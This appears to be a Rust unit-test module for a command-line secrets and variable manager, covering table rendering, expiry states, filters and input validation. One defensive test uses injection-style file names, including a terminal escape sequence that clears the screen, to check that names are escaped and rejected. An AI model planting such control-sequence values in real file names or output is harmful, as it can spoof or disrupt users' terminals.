        assert_eq!(file_size_text(0), "0.0 KiB");
        assert_eq!(file_size_text(1), "0.1 KiB");
        assert_eq!(file_size_text(1024), "1.0 KiB");
        assert_eq!(file_size_text(1025), "1.1 KiB");
        assert_eq!(file_size_text(2_800), "2.8 KiB");
        assert_eq!(file_size_text(49_152), "48.0 KiB");
    }

    #[test]
    fn the_table_shows_the_format_and_for_a_file_its_name_and_size_only() {
        let mut rows = vec![
            entry(None, None, "TEXTUAL", true),
            entry(None, None, "MULTI", true),
            entry(Some("r"), None, "KEYSTORE", true),
            entry(Some("r"), None, "NONAME", false),
        ];
        rows[1].format = ValueFormat::Multiline;
        rows[2].format = ValueFormat::File;
        rows[2].file_name = Some(fname("release.jks"));
        rows[2].file_size = Some(2_800);
        rows[3].format = ValueFormat::File;
        rows[3].file_size = Some(10);
        let table = render_table(&rows, NOW);
        let lines: Vec<&str> = table.lines().collect();
        let words = |i: usize| lines[i].split_whitespace().collect::<Vec<_>>();
        assert_eq!(words(1)[4], "text");
        assert_eq!(words(2)[4], "multiline");
        assert_eq!(words(3)[4], "file");
        assert_eq!(
            &words(3)[words(3).len() - 3..],
            ["2.8", "KiB", "release.jks"]
        );
        assert_eq!(&words(4)[words(4).len() - 3..], ["0.1", "KiB", "-"]);
        // Nothing but a File has a size.
        for i in [1, 2] {
            assert_eq!(&words(i)[words(i).len() - 2..], ["-", "-"]);
        }
        // No valid file name can hold what `escape_name` changes: `FileName` refuses control
        // characters, and a backslash splits the name. So the escape in the table is a second
        // line of defence that no `FileName` can reach, and the table shows a name as it is.
        for hostile in ["a\x1b[2Jb", "a\nb", "a\\b", "a\u{7f}b"] {
            assert_ne!(escape_name(hostile), hostile);
            assert!(
                FileName::from_stored(hostile).is_err(),
                "{hostile:?} became a valid file name: test the table with it"
            );
        }
        rows[2].file_name = Some(fname("ünï code.p12"));
        assert!(render_table(&rows, NOW).contains("ünï code.p12"));
    }

    #[test]
    fn plan_lines_say_what_will_happen() {
        let name = n("DB_PASSWORD");
        let t = "environment myapp/production";
        let plan = |existing, choice| plan_line(&name, t, existing, choice);
        assert_eq!(
            plan(None, SecuredChoice::Keep),
            "Setting DB_PASSWORD in environment myapp/production: new, secured"
        );
        assert_eq!(
            plan(None, SecuredChoice::Plain),
            "Setting DB_PASSWORD in environment myapp/production: new, plain"
        );
        assert_eq!(
            plan(Some((3, false)), SecuredChoice::Keep),
            "Setting DB_PASSWORD in environment myapp/production: replacing version 3, plain"
        );
        assert_eq!(
            plan(Some((3, true)), SecuredChoice::Secured),
            "Setting DB_PASSWORD in environment myapp/production: replacing version 3, secured"
        );
        assert_eq!(
            plan(Some((3, false)), SecuredChoice::Secured),
            "Setting DB_PASSWORD in environment myapp/production: replacing version 3; \
             it becomes secured for good (3 versions re-encrypted)"
        );
        assert!(plan(Some((1, false)), SecuredChoice::Secured).contains("(1 version re-"));
    }

    #[test]
    fn targets_are_described_in_words() {
        let r = RepositorySlug::new("myapp").unwrap();
        let e = EnvironmentName::new("production").unwrap();
        assert_eq!(describe(&Selector::Global), "global");
        assert_eq!(
            describe(&Selector::Repository(r.clone())),
            "repository myapp"
        );
        assert_eq!(
            describe(&Selector::Environment(r, e)),
            "environment myapp/production"
        );
    }

    #[test]
    fn the_table_has_a_header_and_aligned_columns() {
        let entries = vec![
            entry(None, None, "LOG_LEVEL", false),
            entry(Some("myapp"), None, "API_KEY", true),
            entry(Some("myapp"), Some("production"), "DB_PASSWORD", true),
        ];
        let table = render_table(&entries, NOW);
        let lines: Vec<&str> = table.lines().collect();
        assert_eq!(lines.len(), 4);
        assert!(lines[0].starts_with("SCOPE"));
        assert!(
            lines[0].ends_with("STATE    EXPIRES (UTC)  SIZE  FILE NAME"),
            "{}",
            lines[0]
        );
        assert_eq!(
            lines[1].split_whitespace().collect::<Vec<_>>(),
            [
                "global",
                "-",
                "-",
                "LOG_LEVEL",
                "text",
                "no",
                "3",
                "2000-02-29",
                "00:00",
                "enabled",
                "-",
                "-",
                "-"
            ]
        );
        assert_eq!(
            lines[3].split_whitespace().collect::<Vec<_>>(),
            [
                "environment",
                "myapp",
                "production",
                "DB_PASSWORD",
                "text",
                "yes",
                "3",
                "2000-02-29",
                "00:00",
                "enabled",
                "-",
                "-",
                "-"
            ]
        );
        // The columns line up: the NAME column starts at the same offset on every row.
        let offset = |l: &str, word: &str| l.find(word).unwrap();
        assert_eq!(offset(lines[0], "NAME"), offset(lines[1], "LOG_LEVEL"));
        assert_eq!(offset(lines[0], "NAME"), offset(lines[3], "DB_PASSWORD"));
        for l in &lines {
            assert_eq!(l.trim_end(), *l);
        }
    }

    #[test]
    fn only_yes_is_a_yes() {
        for yes in ["y", "Y", "yes", " YES \n"] {
            assert!(is_yes(yes), "{yes:?}");
        }
        for no in ["", "n", "no", "yep", "ye", "y y"] {
            assert!(!is_yes(no), "{no:?}");
        }
    }

    #[test]
    fn entries_are_matched_by_their_exact_target() {
        let global = entry(None, None, "A", false);
        let repo = entry(Some("r"), None, "A", false);
        let env = entry(Some("r"), Some("e"), "A", false);
        let r = RepositorySlug::new("r").unwrap();
        let e = EnvironmentName::new("e").unwrap();
        assert!(lives_at(&global, &Selector::Global));
        assert!(!lives_at(&repo, &Selector::Global));
        assert!(lives_at(&repo, &Selector::Repository(r.clone())));
        assert!(!lives_at(&env, &Selector::Repository(r.clone())));
        assert!(lives_at(&env, &Selector::Environment(r.clone(), e.clone())));
        assert!(!lives_at(&repo, &Selector::Environment(r, e)));
        assert!(!lives_at(&global, &Selector::All));
    }

    #[test]
    fn a_bad_name_is_a_usage_error_that_is_not_echoed() {
        use std::ffi::OsString;
        assert!(parse_name(OsStr::new("DB_PASSWORD")).is_ok());
        for bad in ["", "1X", "a b", "hunter2 is my password"] {
            assert_eq!(parse_name(&OsString::from(bad)), Err(EXIT_USAGE));
        }
    }

    #[allow(clippy::unnecessary_wraps)] // the listing field is an `Option`
    fn lc(enabled: bool, expires_at: Option<i64>) -> Option<VarLifecycle> {
        Some(VarLifecycle {
            enabled,
            expires_at,
        })
    }

    #[test]
    fn the_state_follows_the_switch_and_the_expiry() {
        let at = |secs: i64| NOW + secs;
        assert_eq!(life_state(None, NOW), LifeState::Unverified);
        assert_eq!(life_state(lc(true, None), NOW), LifeState::Enabled);
        // At the expiry second itself it is expired; one second before, it is not.
        assert_eq!(life_state(lc(true, Some(NOW)), NOW), LifeState::Expired);
        assert_eq!(
            life_state(lc(true, Some(at(1))), NOW),
            LifeState::Expiring { days: 1, at: at(1) }
        );
        // Days are rounded up: 30 days and one second is 31, exactly 30 days is 30.
        for (secs, days) in [(DAY, 1), (DAY + 1, 2), (30 * DAY, 30), (30 * DAY + 1, 31)] {
            assert!(matches!(
                life_state(lc(true, Some(at(secs))), NOW),
                LifeState::Expiring { days: d, .. } if d == days
            ));
        }
        // Disabled wins over expired, and says both.
        assert_eq!(
            life_state(lc(false, None), NOW),
            LifeState::Disabled { expired: false }
        );
        assert_eq!(
            life_state(lc(false, Some(at(-1))), NOW),
            LifeState::Disabled { expired: true }
        );
        assert_eq!(
            life_state(lc(false, Some(at(DAY))), NOW),
            LifeState::Disabled { expired: false }
        );
    }

    #[test]
    fn the_state_column_says_it_in_words() {
        let text = |l| life_state(l, NOW).text();
        assert_eq!(text(None), "(unverified)");
        assert_eq!(text(lc(true, None)), "enabled");
        assert_eq!(text(lc(true, Some(NOW + 3600))), "expires in 1 day");
        assert_eq!(text(lc(true, Some(NOW + 12 * DAY))), "expires in 12 days");
        assert_eq!(text(lc(true, Some(NOW - 1))), "expired");
        assert_eq!(text(lc(false, None)), "disabled");
        assert_eq!(text(lc(false, Some(NOW - 1))), "disabled, expired");
    }

    #[test]
    fn the_table_shows_state_and_expiry() {
        let mut rows = vec![
            entry(None, None, "OFF", false),
            entry(None, None, "SOON", false),
            entry(None, None, "GONE", false),
            entry(None, None, "UNKNOWN", false),
        ];
        rows[0].lifecycle = lc(false, None);
        rows[1].lifecycle = lc(true, Some(NOW + 12 * DAY));
        rows[2].lifecycle = lc(true, Some(NOW - DAY));
        rows[3].lifecycle = None;
        let table = render_table(&rows, NOW);
        let lines: Vec<Vec<&str>> = table
            .lines()
            .map(|l| l.split_whitespace().collect())
            .collect();
        // The UPDATED column is a date and a time, so the STATE column starts at the tenth word;
        // the SIZE and FILE NAME columns close each line ("-" for what is not a file).
        assert_eq!(&lines[1][9..], ["disabled", "-", "-", "-"]);
        assert_eq!(
            &lines[2][9..],
            [
                "expires",
                "in",
                "12",
                "days",
                "2026-12-30",
                "10:30",
                "-",
                "-"
            ]
        );
        assert_eq!(&lines[3][9..10], ["expired"]);
        assert_eq!(&lines[4][9..], ["(unverified)", "-", "-", "-"]);
    }

    #[test]
    fn each_filter_picks_its_variables() {
        let day = |d: i64| lc(true, Some(NOW + d * DAY));
        let cases = [
            ("never expires", lc(true, None)),
            ("soon", day(5)),
            ("at the edge", day(30)),
            ("past the edge", lc(true, Some(NOW + 30 * DAY + 1))),
            ("expired", lc(true, Some(NOW - 1))),
            ("expires now", lc(true, Some(NOW))),
            ("disabled", lc(false, None)),
            ("disabled, expiring", lc(false, Some(NOW + DAY))),
            ("disabled, expired", lc(false, Some(NOW - DAY))),
        ];
        let picked = |filter: LsFilter| -> Vec<&str> {
            cases
                .iter()
                .filter(|(_, l)| filter.matches(*l, NOW))
                .map(|(what, _)| *what)
                .collect()
        };
        assert_eq!(picked(LsFilter::All).len(), cases.len());
        // Expiring: enabled, not expired, within the window (the edge is in).
        assert_eq!(picked(LsFilter::Expiring(30)), ["soon", "at the edge"]);
        assert_eq!(picked(LsFilter::Expiring(7)), ["soon"]);
        assert_eq!(
            picked(LsFilter::Expiring(31)),
            ["soon", "at the edge", "past the edge"]
        );
        assert_eq!(
            picked(LsFilter::Disabled),
            ["disabled", "disabled, expiring", "disabled, expired"]
        );
        assert_eq!(
            picked(LsFilter::Expired),
            ["expired", "expires now", "disabled, expired"]
        );
        // A lifecycle that is not trusted matches nothing.
        for f in [
            LsFilter::Expiring(30),
            LsFilter::Disabled,
            LsFilter::Expired,
        ] {
            assert!(!f.matches(None, NOW));
        }
    }

    #[test]
    fn a_new_expiry_is_checked_against_the_daemons_time() {
        let at = ExpirySpec::At;
        let check = |spec, stored| precheck_expiry(spec, stored, NOW, "--expires never");
        assert!(check(at(NOW + 1), None).is_ok());
        assert!(check(ExpirySpec::Keep, Some(NOW - DAY)).is_ok());
        assert!(check(ExpirySpec::Never, None).is_ok());
        assert!(check(ExpirySpec::Days(90), None).is_ok());
        let past = check(at(NOW - DAY), None).unwrap_err();
        assert!(past.contains("must be in the future"), "{past}");
        assert!(past.contains("(now: 2026-12-18 10:30 UTC)"), "{past}");
        assert!(past.contains("--expires never"), "{past}");
        assert!(check(at(NOW), None).is_err());
        // An unchanged expiry is kept, even in the past.
        assert!(check(at(NOW - DAY), Some(NOW - DAY)).is_ok());
        assert!(check(at(NOW - DAY), Some(NOW - 2 * DAY)).is_err());
        let far = check(at(NOW + MAX_EXPIRY_SECS + 1), None).unwrap_err();
        assert!(far.contains("within 10 years"), "{far}");
        assert!(check(at(NOW + MAX_EXPIRY_SECS), None).is_ok());
    }

    #[test]
    fn empty_results_name_the_next_step() {
        for f in [
            LsFilter::All,
            LsFilter::Expiring(30),
            LsFilter::Disabled,
            LsFilter::Expired,
        ] {
            assert!(f.nothing().contains("`serafd var "), "{}", f.nothing());
        }
    }
}
